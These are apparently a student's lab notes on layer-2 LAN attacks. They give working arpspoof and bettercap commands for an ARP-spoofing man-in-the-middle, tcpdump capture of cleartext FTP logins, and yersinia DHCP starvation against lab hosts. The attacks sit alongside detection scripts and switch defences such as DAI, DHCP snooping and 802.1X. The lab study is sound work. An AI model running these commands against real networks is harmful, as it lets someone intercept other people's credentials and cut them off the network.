# Week 14 · Layer-2 & LAN attacks — my notes

<!-- Personal capture at the top: fill these in your own words as you go.
     Reference sections are below the line. -->

## My capture

### What I learned (in my own words)


### Why ARP spoofing works (the one-line reason)


### The gateway MAC on my victim: before vs after poisoning
- before:
- after:


### DHCP: starvation vs rogue (one line each)
- starvation —
- rogue DHCP —


### The switch control that stops each attack (DAI / snooping / port-security / 802.1X)


### What broke / gotchas (mine)


### Follow-ups / questions for next week (DNS & protocol security)


---

# Glossary — abbreviations & keywords

| Term | Meaning |
|---|---|
| **MAC** | Layer-2 hardware address of a NIC |
| **ARP** | Address Resolution Protocol — IP → MAC on the LAN (op 1 request, op 2 reply) |
| **gratuitous ARP** | unsolicited "is-at" reply — the poisoning vehicle |
| **ARP spoofing / poisoning** | forged "is-at" to redirect an IP's traffic to the attacker |
| **MITM** | man-in-the-middle — attacker relays + reads two parties' traffic |
| **ip_forward** | Linux sysctl; `1` relays intercepted traffic (silent MITM), `0` = DoS |
| **DHCP / DORA** | Discover → Offer → Request → Ack |
| **DHCP starvation** | flood Discovers (fake MACs) to exhaust the pool (DoS) |
| **rogue DHCP** | attacker's server hands out itself as gateway/DNS |
| **MAC flooding** | overflow the switch CAM table → fail-open → sniff all |
| **CAM table** | switch MAC-address table (MAC ↔ port) |
| **VLAN / 802.1Q** | virtual LAN / its tag (12-bit VID); VLAN hopping = switch-spoof / double-tag |
| **DAI** | Dynamic ARP Inspection — drops ARP that disagrees with the snooping table |
| **DHCP snooping** | trust DHCP only from approved ports; builds the IP↔MAC↔port binding table |
| **port security / 802.1X** | pin MACs per port / authenticate the device before the port opens |

# Reference

## 1. ARP spoofing MITM (Kali → between .30 and .1)

```bash
# relay intercepted traffic so the victim stays online (silent MITM):
cat /proc/sys/net/ipv4/ip_forward                     # 0 = off
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward        # 1 = relay on
# poison BOTH directions (two shells, leave running):
sudo arpspoof -i eth1 -t 192.168.56.30 192.168.56.1    # tell .30: gateway is at my MAC
sudo arpspoof -i eth1 -t 192.168.56.1  192.168.56.30   # tell .1 : victim  is at my MAC
# all-in-one alternative:
sudo bettercap -iface eth1    # > set arp.spoof.targets 192.168.56.30 ; arp.spoof on ; net.sniff on
```

## 2. Prove it + read the traffic

```bash
ip neigh show 192.168.56.1                              # on VICTIM: gateway now = Kali's MAC
sudo tcpdump -i eth1 -A 'tcp port 21 or tcp port 80' -w mitm.pcap   # capture on Kali
# victim logs in to FTP -> Follow TCP Stream in Wireshark -> USER/PASS in the clear
```

## 3. DHCP attacks

```bash
# on .30: tiny DHCP server to attack
sudo apt-get install -y isc-dhcp-server   # range 192.168.56.100-110 in /etc/dhcp/dhcpd.conf
# Kali: starvation (exhaust the pool)
sudo yersinia -I                           # DHCP -> flood DISCOVER   (or a scapy DISCOVER loop)
# on .30: watch the pool drain
sudo dhcp-lease-list
```

## 4. Detect + see the packets

```bash
python3 demo/craft_arp.py                               # SHOW the forged ARP + DHCP packets (sends nothing)
sudo tcpdump -i eth1 arp -w arp.pcap                    # capture ARP during the attack
python3 demo/arp_monitor.py arp.pcap                    # alert on duplicate IP->MAC + flood
python3 demo/arp_monitor.py demo/samples/arp-spoof.pcap # try it on the provided sample
sudo python3 demo/arp_monitor.py --iface eth1           # or live
```

## 5. Defend (prove the host-side one)

```bash
# static ARP: pin the gateway's REAL mac -> spoof bounces off
sudo ip neigh replace 192.168.56.1 lladdr 0a:00:27:00:00:01 dev enp0s8 nud permanent
ip neigh show 192.168.56.1                              # PERMANENT
# switch-side (where it really belongs): DHCP snooping -> DAI -> port security -> 802.1X
```

## 6. Gotchas

| Symptom | Cause | Fix |
|---|---|---|
| victim loses internet during the attack | `ip_forward` is 0 — you're dropping, not relaying | `echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward` |
| return traffic never reaches Kali | only poisoned one direction | poison **both** (victim→gw AND gw→victim) |
| spoof "doesn't take" on the victim | a static/permanent ARP entry is pinning it | that's the defence working; flush to test (`ip neigh flush all`) |
| wrong interface / nothing happens | used the NAT NIC, not the host-only one | target `eth1` (the `192.168.56.0/24` NIC) |
| victim network broken after I stop | caches still poisoned | `arpspoof` re-ARPs on exit; else `sudo ip neigh flush all`, or restore snapshot |
| DHCP starvation does nothing | no DHCP server on the segment | start isc-dhcp-server on `.30` first (host-only has no DHCP) |

## 7. Tie-in + where this goes

- **Your L2-switch background:** you built the plane these attacks target (CAM tables, ARP forwarding, DORA). The defences — DHCP snooping, DAI, port security, 802.1X — are switch config you already understand; now you can specify them as a *security* architect.
- **Last week (traffic analysis):** the MITM is what makes another host's cleartext readable — ARP spoof + Week 13 sniffing = captured credentials.
- **Next week (DNS & protocol security):** rogue DHCP/DNS and spoofing continue up the stack; securing the management plane (SNMP/NETCONF) ties back to your NMS work.
- **AI/ML spine:** new-MAC-on-port, binding changes, MAC-per-port and DHCP-Discover rate are high-signal features — and all pullable by SNMP/NETCONF, the telemetry you've shipped at scale.
- **Level 3 (SIEM):** ship `arp_monitor`/arpwatch alerts to Elastic; a duplicate IP↔MAC binding is a low-false-positive standing detection.


## Findings from the visual-lesson build (30 Dec 2026)

- Symptom: no FTP login on Kali during the man-in-the-middle. Cause: spoofed victim ↔ gateway while the server is on the same subnet. Fix: spoof `192.168.56.30` ↔ `192.168.56.20`.
- `sudo ip neigh replace <ip> lladdr <real MAC> dev enp0s8 nud permanent` blocks the spoof for that address. Remove with `sudo ip neigh del <ip> dev enp0s8`.
- `demo/samples/*.pcap` is ignored by `.gitignore`, so a fresh clone does not contain it.
